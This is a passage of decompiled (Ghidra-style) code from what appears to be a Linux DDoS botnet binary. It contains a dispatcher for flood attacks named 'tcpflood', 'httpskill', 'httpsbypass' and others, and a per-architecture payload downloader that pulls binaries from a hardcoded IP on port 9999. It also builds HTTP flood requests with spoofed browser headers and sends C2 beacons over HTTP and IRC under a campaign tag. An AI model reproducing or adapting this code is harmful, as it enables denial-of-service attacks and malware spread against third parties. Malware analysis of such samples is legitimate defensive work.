                              *(char **)(puVar13 + -0xc) = "dns";
                              *(int **)(puVar13 + -0x10) = local_123c;
                              *(undefined4 *)(puVar13 + -0x14) = 0x804a25a;
                              iVar9 = thunk_FUN_08084380();
                              if (iVar9 == 0) {
                                *(undefined4 *)(puVar13 + -4) = 0;
                                *(undefined4 *)(puVar13 + -8) = local_1b0c;
                                *(uint *)(puVar13 + -0xc) = local_1b10 & 0xffff;
                                *(undefined4 *)(puVar13 + -0x10) = uVar2;
                                *(undefined4 *)(puVar13 + -0x14) = 0x804a276;
                                FUN_08052015();
                              }
                              else {
                                *(int *)(puVar13 + -4) = iVar9;
                                *(int *)(puVar13 + -8) = iVar9;
                                *(undefined **)(puVar13 + -0xc) = &DAT_08128068;
                                *(int **)(puVar13 + -0x10) = local_123c;
                                *(undefined4 *)(puVar13 + -0x14) = 0x804a28a;
                                iVar9 = thunk_FUN_08084380();
                                if (iVar9 == 0) {
                                  *(int **)(puVar13 + -4) = local_123c;
                                  *(undefined4 *)(puVar13 + -8) = local_1b0c;
                                  *(uint *)(puVar13 + -0xc) = local_1b10 & 0xffff;
                                  *(undefined4 *)(puVar13 + -0x10) = uVar2;
                                  *(undefined4 *)(puVar13 + -0x14) = 0x804a2a6;
                                  FUN_08052389();
                                }
                                else {
                                  *(undefined4 *)(puVar13 + -4) = extraout_ECX_02;
                                  *(undefined4 *)(puVar13 + -8) = extraout_ECX_02;
                                  *(char **)(puVar13 + -0xc) = "greip";
                                  *(int **)(puVar13 + -0x10) = local_123c;
                                  *(undefined4 *)(puVar13 + -0x14) = 0x804a2ba;
                                  uVar17 = thunk_FUN_08084380();
                                  iVar9 = (int)uVar17;
                                  if (iVar9 == 0) {
                                    *(int *)(puVar13 + -4) = (int)((ulonglong)uVar17 >> 0x20);
                                    *(undefined4 *)(puVar13 + -8) = local_1b0c;
                                    *(uint *)(puVar13 + -0xc) = local_1b10 & 0xffff;
                                    *(undefined4 *)(puVar13 + -0x10) = uVar2;
                                    *(undefined4 *)(puVar13 + -0x14) = 0x804a2d6;
                                    FUN_08052466();
                                  }
                                  else {
                                    *(int *)(puVar13 + -4) = iVar9;
                                    *(int *)(puVar13 + -8) = iVar9;
                                    *(char **)(puVar13 + -0xc) = "tcpflood";
                                    *(int **)(puVar13 + -0x10) = local_123c;
                                    *(undefined4 *)(puVar13 + -0x14) = 0x804a2ea;
                                    iVar9 = thunk_FUN_08084380();
                                    if (iVar9 == 0) {
                                      *(undefined4 *)(puVar13 + -4) = 0;
                                      *(undefined4 *)(puVar13 + -8) = local_1b0c;
                                      *(uint *)(puVar13 + -0xc) = local_1b10 & 0xffff;
                                      *(undefined4 *)(puVar13 + -0x10) = uVar2;
                                      *(undefined4 *)(puVar13 + -0x14) = 0x804a306;
                                      FUN_080520f2();
                                    }
                                    else {
                                      *(int *)(puVar13 + -4) = iVar9;
                                      *(int *)(puVar13 + -8) = iVar9;
                                      *(char **)(puVar13 + -0xc) = "tcpstorm";
                                      *(int **)(puVar13 + -0x10) = local_123c;
                                      *(undefined4 *)(puVar13 + -0x14) = 0x804a31a;
                                      iVar9 = thunk_FUN_08084380();
                                      if (iVar9 == 0) {
                                        *(undefined4 *)(puVar13 + -4) = 0;
                                        *(undefined4 *)(puVar13 + -8) = local_1b0c;
                                        *(uint *)(puVar13 + -0xc) = local_1b10 & 0xffff;
                                        *(undefined4 *)(puVar13 + -0x10) = uVar2;
                                        *(undefined4 *)(puVar13 + -0x14) = 0x804a336;
                                        FUN_080521cf();
                                      }
                                      else {
                                        *(int *)(puVar13 + -4) = iVar9;
                                        *(int *)(puVar13 + -8) = iVar9;
                                        *(char **)(puVar13 + -0xc) = "tcpbypass";
                                        *(int **)(puVar13 + -0x10) = local_123c;
                                        *(undefined4 *)(puVar13 + -0x14) = 0x804a34a;
                                        uVar17 = thunk_FUN_08084380();
                                        uVar11 = (undefined4)((ulonglong)uVar17 >> 0x20);
                                        if ((int)uVar17 == 0) {
                                          *(undefined4 *)(puVar13 + -4) = extraout_ECX_03;
                                          *(undefined4 *)(puVar13 + -8) = local_1b0c;
                                          *(uint *)(puVar13 + -0xc) = local_1b10 & 0xffff;
                                          *(undefined4 *)(puVar13 + -0x10) = uVar2;
                                          *(undefined4 *)(puVar13 + -0x14) = 0x804a366;
                                          FUN_080522ac();
                                        }
                                        else {
                                          *(undefined4 *)(puVar13 + -4) = uVar11;
                                          *(undefined4 *)(puVar13 + -8) = uVar11;
                                          *(char **)(puVar13 + -0xc) = "httpskill";
                                          *(int **)(puVar13 + -0x10) = local_123c;
                                          *(undefined4 *)(puVar13 + -0x14) = 0x804a380;
                                          iVar9 = thunk_FUN_08084380();
                                          if (iVar9 == 0) {
                                            *(undefined4 *)(puVar13 + -4) = 0;
                                            *(undefined4 *)(puVar13 + -8) = local_1b0c;
                                            *(uint *)(puVar13 + -0xc) = local_1b10 & 0xffff;
                                            *(int **)(puVar13 + -0x10) = &local_1020;
                                            *(undefined4 *)(puVar13 + -0x14) = 0x804a39c;
                                            FUN_08052543();
                                          }
                                          else {
                                            *(int *)(puVar13 + -4) = iVar9;
                                            *(int *)(puVar13 + -8) = iVar9;
                                            *(char **)(puVar13 + -0xc) = "httpspost";
                                            *(int **)(puVar13 + -0x10) = local_123c;
                                            *(undefined4 *)(puVar13 + -0x14) = 0x804a3ad;
                                            iVar9 = thunk_FUN_08084380();
                                            if (iVar9 == 0) {
                                              *(undefined4 *)(puVar13 + -4) = 0;
                                              *(undefined4 *)(puVar13 + -8) = local_1b0c;
                                              *(uint *)(puVar13 + -0xc) = local_1b10 & 0xffff;
                                              *(int **)(puVar13 + -0x10) = &local_1020;
                                              *(undefined4 *)(puVar13 + -0x14) = 0x804a3c9;
                                              FUN_0805255f();
                                            }
                                            else {
                                              *(int *)(puVar13 + -4) = iVar9;
                                              *(int *)(puVar13 + -8) = iVar9;
                                              *(char **)(puVar13 + -0xc) = "httpsbypass";
                                              *(int **)(puVar13 + -0x10) = local_123c;
                                              *(undefined4 *)(puVar13 + -0x14) = 0x804a3da;
                                              iVar9 = thunk_FUN_08084380();
                                              if (iVar9 == 0) {
                                                *(undefined4 *)(puVar13 + -4) = 0;
                                                *(undefined4 *)(puVar13 + -8) = local_1b0c;
                                                *(uint *)(puVar13 + -0xc) = local_1b10 & 0xffff;
                                                *(int **)(puVar13 + -0x10) = &local_1020;
                                                *(undefined4 *)(puVar13 + -0x14) = 0x804a3fa;
                                                FUN_0805257d();
                                              }
                                            }
                                          }
                                        }
                                      }
                                    }
                                  }
                                }
                              }
                            }
                          }
                        }
                      } while( true );
                    }
                  }
                }
LAB_0804a82c:
                *(uint *)(puVar13 + -0x10) = local_1b20;
                *(undefined4 *)(puVar13 + -0x14) = 0x804a83a;
                FUN_080929c0();
                *(undefined4 *)(puVar13 + -0x10) = 5;
                *(undefined4 *)(puVar13 + -0x14) = 0x804a846;
                FUN_080913e0();
              } while( true );
            }
          }
        }
LAB_08049c6d:
        uVar2 = 0;
        goto LAB_0804a853;
      }
    }
  }
LAB_0804a84e:
  uVar2 = 1;
LAB_0804a853:
  if (local_20 == *(int *)(in_GS_OFFSET + 0x14)) {
    return uVar2;
  }
  FUN_08096780();
}

// ---- entry @ 0804a8a0 ----
void processEntry entry(undefined4 param_1,undefined4 param_2)

{
  undefined1 auStack_4 [4];
  
  FUN_08067db0(&DAT_0804a8cd,param_2,&stack0x00000004,0,0,param_1,auStack_4);
  do {
  } while( true );
}

// ---- FUN_0804addf @ 0804addf ----
void __regparm3 FUN_0804addf(undefined4 param_1,undefined4 param_2)

{
  int iVar1;
  
  iVar1 = FUN_080934c0("/dev/urandom",0);
  if (-1 < iVar1) {
    FUN_08093540(iVar1,param_1,param_2,iVar1);
    FUN_080929c0(iVar1);
  }
  return;
}

// ---- FUN_0804c239 @ 0804c239 ----

undefined4 FUN_0804c239(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  undefined4 extraout_ECX;
  int in_GS_OFFSET;
  undefined1 local_30 [32];
  int local_10;
  
  local_10 = *(int *)(in_GS_OFFSET + 0x14);
  FUN_0804aabd();
  FUN_0804bce3(param_1,param_2,param_3,local_30);
  FUN_0804aaea();
  if (local_10 != *(int *)(in_GS_OFFSET + 0x14)) {
    FUN_08096780();
  }
  return extraout_ECX;
}

// ---- FUN_0804c291 @ 0804c291 ----

undefined4 FUN_0804c291(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  undefined4 extraout_ECX;
  int in_GS_OFFSET;
  undefined1 local_40 [32];
  int local_20;
  
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  FUN_0804aabd();
  FUN_0804bf5e(param_1,param_2,param_3,param_4,local_40);
  FUN_0804aaea();
  if (local_20 != *(int *)(in_GS_OFFSET + 0x14)) {
    FUN_08096780();
  }
  return extraout_ECX;
}

// ---- FUN_0804c2fd @ 0804c2fd ----
int __regparm3 FUN_0804c2fd(undefined4 *param_1)

{
  int iVar1;
  int iVar2;
  undefined4 extraout_ECX;
  undefined4 extraout_ECX_00;
  undefined4 uVar3;
  undefined4 *puVar4;
  int in_GS_OFFSET;
  undefined1 uVar5;
  undefined4 local_2c;
  undefined4 *puStack_28;
  int iStack_24;
  int iStack_20;
  undefined1 auStack_1c [8];
  uint local_14;
  int local_10;
  
  puVar4 = (undefined4 *)auStack_1c;
  local_10 = *(int *)(in_GS_OFFSET + 0x14);
  iStack_20 = 0x804c321;
  iVar1 = FUN_08090480();
  uVar5 = iVar1 < 0;
  uVar3 = extraout_ECX;
  if (iVar1 == 0) {
    local_2c = *param_1;
    puVar4 = &local_2c;
    puStack_28 = param_1;
    iStack_24 = iVar1;
    iStack_20 = iVar1;
    FUN_0808ff90();
    local_2c = 0x7f;
    iVar1 = FUN_0808fd10();
    uVar3 = extraout_ECX_00;
  }
  iVar2 = -1;
  if (!(bool)uVar5) {
    local_14 = 0;
    *(undefined4 *)((int)puVar4 + -4) = uVar3;
    *(undefined4 *)((int)puVar4 + -8) = 0;
    *(uint **)((int)puVar4 + -0xc) = &local_14;
    *(int *)((int)puVar4 + -0x10) = iVar1;
    *(undefined4 *)((int)puVar4 + -0x14) = 0x804c356;
    FUN_080928e0();
    iVar2 = -(uint)((local_14 & 0xff7f) != 0);
  }
  if (local_10 != *(int *)(in_GS_OFFSET + 0x14)) {
    *(undefined4 *)((int)puVar4 + -4) = 0x804c377;
    FUN_08096780();
  }
  return iVar2;
}

// ---- FUN_0804c7eb @ 0804c7eb ----
char * FUN_0804c7eb(int param_1)

{
  undefined4 uVar1;
  int iVar2;
  undefined4 extraout_ECX;
  undefined4 extraout_ECX_00;
  undefined8 uVar3;
  
  if (param_1 != 0) {
    uVar1 = FUN_0804c3ff(param_1);
    iVar2 = FUN_0804c71e(param_1,uVar1,"x86_64");
    if ((iVar2 == -1) && (iVar2 = FUN_0804c71e(param_1,uVar1,"amd64",0), iVar2 == -1)) {
      iVar2 = FUN_0804c71e(param_1,uVar1,&DAT_0812812c,0);
      if ((iVar2 == -1) && (iVar2 = FUN_0804c71e(param_1,uVar1,&DAT_08128175,0), iVar2 == -1)) {
        uVar3 = FUN_0804c71e(param_1,uVar1,&DAT_0812817a,extraout_ECX);
        if ((int)uVar3 == -1) {
          iVar2 = FUN_0804c71e(param_1,uVar1,"aarch64",(int)((ulonglong)uVar3 >> 0x20));
          if ((iVar2 != -1) || (iVar2 = FUN_0804c71e(param_1,uVar1,"arm64",0), iVar2 != -1)) {
            return "wj0s.arm64";
          }
          iVar2 = FUN_0804c71e(param_1,uVar1,"armv7",0);
          if (iVar2 != -1) {
            return "wj0s.arm7";
          }
          iVar2 = FUN_0804c71e(param_1,uVar1,&DAT_08128149,0);
          if (iVar2 == -1) {
            iVar2 = FUN_0804c71e(param_1,uVar1,"mipsel",0);
            if (iVar2 != -1) {
              return "wj0s.mipsel";
            }
            iVar2 = FUN_0804c71e(param_1,uVar1,&DAT_0812815e,0);
            if (iVar2 == -1) {
              uVar3 = FUN_0804c71e(param_1,uVar1,&DAT_08128136,extraout_ECX_00);
              if (((int)uVar3 == -1) &&
                 (iVar2 = FUN_0804c71e(param_1,uVar1,"powerpc",(int)((ulonglong)uVar3 >> 0x20)),
                 iVar2 == -1)) {
                iVar2 = FUN_0804c71e(param_1,uVar1,&DAT_08128123,0);
                if (iVar2 != -1) {
                  return "wj0s.sh4";
                }
                return "wj0s.x86_64";
              }
              return "wj0s.ppc";
            }
            return "wj0s.mips";
          }
          return "wj0s.arm";
        }
      }
      return "wj0s.i686";
    }
  }
  return "wj0s.x86_64";
}

// ---- FUN_0804d638 @ 0804d638 ----
undefined4 FUN_0804d638(char *param_1,char *param_2)

{
  int iVar1;
  undefined4 uVar2;
  int *piVar3;
  int in_GS_OFFSET;
  int *local_364;
  int local_354 [4];
  undefined1 *local_344;
  undefined *local_340;
  undefined *local_33c;
  char *local_338;
  char *local_334;
  char *local_330;
  char *local_32c;
  char *local_328;
  undefined4 local_324;
  char local_320 [256];
  undefined1 local_220 [512];
  int local_20;
  undefined4 uStack_14;
  
  uStack_14 = 0x804d647;
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  if ((param_1 != (char *)0x0) && (param_2 != (char *)0x0)) {
    local_354[0] = DAT_0819e280;
    local_354[1] = DAT_0819e27c;
    local_354[2] = DAT_0819e278;
    local_354[3] = 0;
    for (piVar3 = local_354; *piVar3 != 0; piVar3 = piVar3 + 1) {
      iVar1 = FUN_0804c526();
      if (iVar1 == 0) {
        FUN_08096720(local_320,0x100,2,0x100,"http://%s:%d/%s","217.216.234.216",9999,param_1);
        local_330 = param_2;
        local_340 = &DAT_08128244;
        local_33c = &DAT_08128247;
        local_338 = "10";
        local_334 = "-O";
        local_328 = (char *)0x0;
        local_344 = local_220;
        local_32c = local_320;
        iVar1 = FUN_0804c2fd();
        if ((iVar1 == 0) && (iVar1 = FUN_0804d5a6(param_2), iVar1 != 0)) goto LAB_0804d8c5;
      }
    }
    local_354[3] = 0;
    local_354[0] = DAT_0819e274;
    local_354[1] = DAT_0819e270;
    local_354[2] = DAT_0819e26c;
    for (local_364 = local_354; *local_364 != 0; local_364 = local_364 + 1) {
      iVar1 = FUN_0804c526();
      if (iVar1 == 0) {
        FUN_08096720(local_320,0x100,2,0x100,"http://%s:%d/%s","217.216.234.216",9999,param_1);
        local_340 = &DAT_0812824d;
        local_33c = &DAT_08128250;
        local_338 = param_2;
        local_330 = (char *)0x0;
        local_344 = local_220;
        local_334 = local_320;
        iVar1 = FUN_0804c2fd();
        if ((iVar1 == 0) && (iVar1 = FUN_0804d5a6(param_2), iVar1 != 0)) goto LAB_0804d8c5;
      }
    }
    iVar1 = FUN_0804c526();
    if (iVar1 == 0) {
      local_340 = &DAT_08128253;
      local_33c = &DAT_081446af;
      local_338 = "-p";
      local_334 = "fuckoff";
      local_330 = "217.216.234.216";
      local_328 = param_2;
      local_32c = param_1;
      local_324 = 0;
      local_344 = local_220;
      iVar1 = FUN_0804c2fd();
      if ((iVar1 == 0) && (iVar1 = FUN_0804d5a6(param_2), iVar1 != 0)) {
LAB_0804d8c5:
        uVar2 = 1;
        goto LAB_0804d964;
      }
    }
  }
  uVar2 = 0xffffffff;
LAB_0804d964:
  if (local_20 == *(int *)(in_GS_OFFSET + 0x14)) {
    return uVar2;
  }
  FUN_08096780();
}

// ---- FUN_0804d97d @ 0804d97d ----
int FUN_0804d97d(undefined4 param_1)

{
  int iVar1;
  int iVar2;
  int iVar3;
  undefined4 *puVar4;
  int in_GS_OFFSET;
  byte bVar5;
  undefined2 local_30;
  undefined2 local_2e;
  undefined4 local_2c [3];
  int local_20;
  undefined4 uStack_14;
  
  bVar5 = 0;
  uStack_14 = 0x804d98e;
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  iVar1 = FUN_080963b0(2,2,0);
  iVar3 = 0;
  if (-1 < iVar1) {
    local_30 = 2;
    puVar4 = local_2c;
    for (iVar3 = 3; iVar3 != 0; iVar3 = iVar3 + -1) {
      *puVar4 = 0;
      puVar4 = puVar4 + (uint)bVar5 * -2 + 1;
    }
    local_2e = CONCAT11((char)param_1,(char)((uint)param_1 >> 8));
    local_2c[0] = FUN_08096a70("127.0.0.1");
    iVar2 = FUN_08095c60(iVar1,&local_30,0x10);
    iVar3 = iVar1;
    if (iVar2 < 0) {
      iVar3 = -1;
      FUN_080929c0(iVar1);
    }
  }
  if (local_20 != *(int *)(in_GS_OFFSET + 0x14)) {
    FUN_08096780();
  }
  return iVar3;
}

// ---- FUN_0804e01a @ 0804e01a ----
void __regparm3 FUN_0804e01a(int param_1,ushort param_2,int param_3,undefined4 param_4)

{
  bool bVar1;
  undefined *puVar2;
  undefined *puVar3;
  uint uVar4;
  undefined4 uVar5;
  int iVar6;
  undefined4 extraout_ECX;
  undefined4 extraout_ECX_00;
  undefined4 *puVar7;
  undefined4 *puVar8;
  int iVar9;
  int in_GS_OFFSET;
  bool bVar10;
  byte bVar11;
  int local_9e0;
  undefined1 local_9dc [36];
  undefined4 local_9b8 [192];
  undefined1 local_6b8 [256];
  undefined1 local_5b8 [512];
  undefined1 local_3b8 [64];
  uint local_378;
  undefined4 local_374;
  int local_370;
  undefined4 local_36c;
  uint local_368;
  int local_364;
  undefined1 local_360 [64];
  undefined4 local_320 [64];
  undefined4 local_220 [128];
  int local_20;
  undefined4 uStack_14;
  
  bVar11 = 0;
  uStack_14 = 0x804e02b;
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  FUN_08069280(0xd,1);
  puVar7 = local_320;
  for (iVar6 = 0x40; iVar6 != 0; iVar6 = iVar6 + -1) {
    *puVar7 = 0;
    puVar7 = puVar7 + (uint)bVar11 * -2 + 1;
  }
  puVar7 = local_220;
  for (iVar6 = 0x80; iVar6 != 0; iVar6 = iVar6 + -1) {
    *puVar7 = 0;
    puVar7 = puVar7 + (uint)bVar11 * -2 + 1;
  }
  iVar6 = FUN_08087140(param_1,"http://",7);
  if (iVar6 == 0) {
    local_9e0 = param_1 + 7;
    bVar10 = true;
    bVar1 = false;
  }
  else {
    iVar6 = FUN_08087140(param_1,"https://",8,0);
    bVar10 = iVar6 == 0;
    local_9e0 = param_1;
    if (bVar10) {
      local_9e0 = param_1 + 8;
    }
    bVar1 = true;
  }
  puVar2 = (undefined *)thunk_FUN_080841d0(local_9e0,0x2f,puVar7,puVar7);
  puVar3 = (undefined *)thunk_FUN_080841d0(local_9e0,0x3a);
  if (puVar3 == (undefined *)0x0) {
    if (puVar2 == (undefined *)0x0) {
      FUN_0804c4f9(local_320,local_9e0,0,0);
      if (param_2 == 0) {
        uVar4 = (-(uint)!(bool)(bVar1 & bVar10) & 0xfffffe95) + 0x1bb;
      }
      else {
        uVar4 = (uint)param_2;
      }
      puVar2 = &DAT_081453da;
      uVar5 = extraout_ECX_00;
      goto LAB_0804e275;
    }
  }
  else if ((puVar2 == (undefined *)0x0) || (puVar3 < puVar2)) {
    iVar6 = (int)puVar3 - local_9e0;
    if (0xff < iVar6) {
      iVar6 = 0xff;
    }
    FUN_080965e0(local_320,local_9e0,iVar6,0x100);
    *(undefined1 *)((int)local_320 + iVar6) = 0;
    uVar4 = FUN_080697a0(puVar3 + 1);
    if ((int)uVar4 < 1) {
      if (param_2 == 0) {
        uVar4 = (-(uint)!bVar1 & 0xfffffe95) + 0x1bb;
      }
      else {
        uVar4 = (uint)param_2;
      }
    }
    uVar5 = extraout_ECX;
    if (puVar2 == (undefined *)0x0) {
      puVar2 = &DAT_081453da;
      uVar5 = 0;
    }
    goto LAB_0804e275;
  }
  iVar6 = (int)puVar2 - local_9e0;
  if (0xff < iVar6) {
    iVar6 = 0xff;
  }
  uVar5 = FUN_080965e0(local_320,local_9e0,iVar6,0x100);
  *(undefined1 *)((int)local_320 + iVar6) = 0;
  if (param_2 == 0) {
    uVar4 = (-(uint)!bVar1 & 0xfffffe95) + 0x1bb;
  }
  else {
    uVar4 = (uint)param_2;
  }
LAB_0804e275:
  FUN_0804c4f9(local_220,puVar2,uVar5,uVar5);
  iVar6 = FUN_0804c9fa(local_320);
  if (iVar6 != 0) {
    uVar5 = FUN_08096800(iVar6);
    FUN_0804c4f9(local_360,uVar5);
    FUN_0804c4f9(local_6b8,local_320);
    FUN_0804c4f9(local_5b8,local_220);
    FUN_0804c4f9(local_3b8,local_360);
    local_374 = param_4;
    local_378 = uVar4;
    local_36c = FUN_0804c3ff(local_220);
    iVar6 = thunk_FUN_080841d0(local_220,0x3f);
    local_368 = (uint)(iVar6 != 0);
    local_364 = FUN_0808f630(0);
    local_364 = local_364 + param_3;
    iVar6 = FUN_080922b0(0x54);
    if (0x40 < iVar6) {
      iVar6 = 0x40;
    }
    if (iVar6 < 1) {
      iVar6 = 1;
    }
    iVar9 = iVar6 * 4;
    if (0xc0 < iVar9) {
      iVar9 = 0xc0;
    }
    if (iVar9 < 0x10) {
      iVar9 = 0x10;
    }
    local_370 = iVar6 * 0x18 + 0xc0;
    if (0x400 < local_370) {
      local_370 = 0x400;
    }
    FUN_0807a470(local_9dc);
    FUN_0807a4c0(local_9dc,0x30000);
    puVar7 = local_9b8;
    do {
      puVar8 = puVar7 + 1;
      FUN_0807ad40(puVar7,local_9dc,&DAT_080503b8,local_6b8);
      puVar7 = puVar8;
    } while (puVar8 != local_9b8 + iVar9);
    iVar6 = 0;
    uVar5 = FUN_0807a430(local_9dc);
    do {
      puVar7 = local_9b8 + iVar6;
      iVar6 = iVar6 + 1;
      uVar5 = FUN_0807c000(*puVar7,0,uVar5,uVar5);
    } while (iVar6 != iVar9);
  }
  if (local_20 == *(int *)(in_GS_OFFSET + 0x14)) {
    return;
  }
  FUN_08096780();
}

// ---- FUN_0804e443 @ 0804e443 ----
undefined4 FUN_0804e443(int param_1)

{
  int iVar1;
  int iVar2;
  uint uVar3;
  undefined4 uVar4;
  char *pcVar5;
  undefined4 uVar6;
  undefined4 uVar7;
  undefined4 uVar8;
  undefined4 uVar9;
  undefined4 uVar10;
  uint uVar11;
  undefined4 extraout_ECX;
  char *extraout_ECX_00;
  char *pcVar12;
  undefined **ppuVar13;
  char *unaff_EDI;
  undefined4 *puVar14;
  int in_GS_OFFSET;
  byte bVar15;
  undefined8 uVar16;
  char *pcVar17;
  char *pcVar18;
  char *pcVar19;
  char *local_325c;
  undefined4 local_3248;
  undefined4 local_3244 [9];
  char local_3220;
  char local_321f;
  undefined1 local_3020 [4096];
  undefined1 local_2020 [8192];
  int local_20;
  
  bVar15 = 0;
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  do {
    iVar1 = FUN_0808f630(0);
    if (*(int *)(param_1 + 0x344) <= iVar1) {
      if (local_20 == *(int *)(in_GS_OFFSET + 0x14)) {
        return 0;
      }
      FUN_08096780();
    }
    iVar1 = FUN_08055b3a(param_1 + 0x300,param_1,*(undefined4 *)(param_1 + 0x340),4000,1);
    if (iVar1 == 0) {
      iVar1 = 1000;
    }
    else {
      iVar2 = FUN_0805907f(iVar1);
      if (-1 < iVar2) {
        local_3248 = 1;
        FUN_080961a0(iVar2,6,1,&local_3248,4);
      }
      uVar3 = FUN_0804da36();
      local_325c = (char *)0x0;
      do {
        iVar2 = FUN_0808f630(0);
        if (*(int *)(param_1 + 0x344) <= iVar2) break;
        uVar4 = FUN_08052cdc();
        FUN_0804c4f9(&local_3220,param_1 + 0x100,extraout_ECX,extraout_ECX);
        pcVar5 = (char *)FUN_0804da36();
        if ((local_3220 == '/') && (local_321f == '\0')) {
          ppuVar13 = &PTR_DAT_08191080;
          puVar14 = local_3244;
          for (iVar2 = 9; iVar2 != 0; iVar2 = iVar2 + -1) {
            *puVar14 = *ppuVar13;
            ppuVar13 = ppuVar13 + (uint)bVar15 * -2 + 1;
            puVar14 = puVar14 + (uint)bVar15 * -2 + 1;
          }
          pcVar12 = (char *)((uint)pcVar5 % 9);
          pcVar18 = (char *)local_3244[(int)pcVar12];
          pcVar17 = "%s?_=%u";
          pcVar19 = pcVar18;
          if (*pcVar18 == '\0') {
            pcVar17 = "/?_=%u";
            pcVar19 = pcVar5;
            pcVar5 = pcVar18;
            pcVar12 = pcVar18;
          }
          pcVar5 = (char *)FUN_08096720(local_3020,0x280,2,0x280,pcVar17,pcVar19,pcVar5,pcVar12);
          unaff_EDI = pcVar5;
        }
        else {
          iVar2 = thunk_FUN_080841d0(&local_3220,0x3f,pcVar5,pcVar5);
          pcVar18 = "%s&_=%u";
          if (iVar2 == 0) {
            pcVar18 = "%s?_=%u";
            unaff_EDI = extraout_ECX_00;
          }
          FUN_08096720(local_3020,0x280,2,0x280,pcVar18,&local_3220,pcVar5,unaff_EDI);
        }
        FUN_0804c4f9(&local_3220,local_3020,pcVar5,unaff_EDI);
        uVar6 = FUN_08052caf();
        uVar7 = FUN_08052c55();
        uVar8 = FUN_08052c82();
        uVar9 = FUN_08052c28();
        unaff_EDI = (char *)FUN_08052bce();
        uVar10 = FUN_08052bfb();
        uVar16 = FUN_08052ba1();
        uVar4 = FUN_08096720(local_3020,0x1000,2,0x1000,
                             "%s %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: %s\r\nAccept: %s\r\nAccept-Language: %s\r\nAccept-Encoding: %s\r\nCache-Control: %s\r\nConnection: keep-alive\r\nUpgrade-Insecure-Requests: 1\r\nSec-Fetch-Dest: document\r\nSec-Fetch-Mode: navigate\r\nSec-Fetch-Site: none\r\nSec-Fetch-User: ?1\r\nsec-ch-ua: %s\r\nX-Forwarded-For: %s\r\n\r\n"
                             ,uVar4,&local_3220,param_1,(int)uVar16,uVar10,unaff_EDI,uVar9,uVar8,
                             uVar7,uVar6,(int)((ulonglong)uVar16 >> 0x20));
        iVar2 = FUN_08058fba(iVar1,local_3020,uVar4);
        if (iVar2 < 1) break;
        FUN_08058ffb(iVar1,local_2020,0x2000,iVar2);
        if ((local_325c == (char *)0x0) ||
           (uVar11 = FUN_0804da36(), (uint)local_325c % ((uVar11 & 3) + 3) != 0)) {
          uVar11 = FUN_0804da36();
          iVar2 = uVar11 % 0x4e21 + 5000;
        }
        else {
          uVar11 = FUN_0804da36();
          iVar2 = uVar11 % 0x11171 + 30000;
        }
        FUN_08095010(iVar2);
        unaff_EDI = local_325c + 1;
        local_325c = unaff_EDI;
      } while ((int)unaff_EDI < (int)(uVar3 % 6 + 3));
      FUN_08059096(iVar1);
      uVar3 = FUN_0804da36();
      iVar1 = uVar3 % 0x2ee1 + 3000;
    }
    FUN_08095010(iVar1);
  } while( true );
}

// ---- FUN_0804eb6c @ 0804eb6c ----
undefined4 FUN_0804eb6c(void)

{
  int iVar1;
  int iVar2;
  undefined2 *puVar3;
  int in_GS_OFFSET;
  byte bVar4;
  undefined4 local_44;
  undefined2 local_40;
  undefined2 local_3e;
  undefined4 local_3c;
  undefined1 local_30 [4];
  undefined4 local_2c;
  int local_20;
  undefined4 uStack_14;
  
  bVar4 = 0;
  uStack_14 = 0x804eb77;
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  iVar1 = FUN_080963b0(2,2,0);
  if (iVar1 < 0) {
    local_2c = FUN_08096a70("127.0.0.1");
  }
  else {
    puVar3 = &local_3e;
    for (iVar2 = 0xe; iVar2 != 0; iVar2 = iVar2 + -1) {
      *(undefined1 *)puVar3 = 0;
      puVar3 = (undefined2 *)((int)puVar3 + (uint)bVar4 * -2 + 1);
    }
    local_40 = 2;
    local_3c = FUN_08096a70("8.8.8.8");
    local_3e = 0x3500;
    FUN_08095d00(iVar1,&local_40,0x10);
    local_44 = 0x10;
    FUN_08095d60(iVar1,local_30,&local_44);
    FUN_080929c0(iVar1);
  }
  if (local_20 != *(int *)(in_GS_OFFSET + 0x14)) {
    FUN_08096780();
  }
  return local_2c;
}

// ---- FUN_0804f59f @ 0804f59f ----
void __regparm3 FUN_0804f59f(undefined4 param_1,undefined4 param_2)

{
  int iVar1;
  undefined4 uVar2;
  int iVar3;
  int in_GS_OFFSET;
  undefined1 local_420 [1024];
  int local_20;
  undefined4 uStack_14;
  
  uStack_14 = 0x804f5aa;
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  iVar1 = FUN_0804f433();
  if (iVar1 != -1) {
    uVar2 = FUN_0808f630(0);
    iVar3 = FUN_08096720(local_420,0x400,2,0x400,
                         "POST /api/v1/beacon HTTP/1.1\r\nHost: %s\r\nUser-Agent: %s\r\nX-Bot-Id: %s\r\nX-Campaign: %s\r\nX-Arch: %s\r\nContent-Type: application/json\r\nContent-Length: 118\r\nConnection: close\r\n\r\n{\"id\":\"%s\",\"cmp\":\"%s\",\"stage\":\"beacon\",\"uptime\":%u,\"token\":\"eyJhbGciOiJIUzI1NiJ9.decoy.token\"}"
                         ,param_2,
                         "Mozilla/5.0 (Windows NT 6.1; WOW64) Chrome/54.0.2840.87 Safari/537.36",
                         &DAT_08147300,"op-cascade-2024","generic",&DAT_08147300,"op-cascade-2024",
                         uVar2);
    if (0 < iVar3) {
      FUN_080960d0(iVar1,local_420,iVar3,0x4000);
    }
    FUN_080929c0(iVar1);
  }
  if (local_20 != *(int *)(in_GS_OFFSET + 0x14)) {
    FUN_08096780();
  }
  return;
}

// ---- FUN_0804f65a @ 0804f65a ----
void FUN_0804f65a(void)

{
  int iVar1;
  int in_GS_OFFSET;
  undefined1 local_220 [512];
  int local_20;
  undefined4 uStack_14;
  
  uStack_14 = 0x804f665;
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  iVar1 = FUN_0804f433();
  if (iVar1 != -1) {
    FUN_08096720(local_220,0x200,2,0x200,
                 "NICK bot-%s\r\nUSER %s 8 * :%s\r\nJOIN #%s\r\nPRIVMSG #%s :HTTPFLOOD ready\r\n",
                 "2a91c4d5e6f7","2a91c4d5e6f7",&DAT_08147300,"op-cascade-2024","op-cascade-2024",
                 iVar1,iVar1);
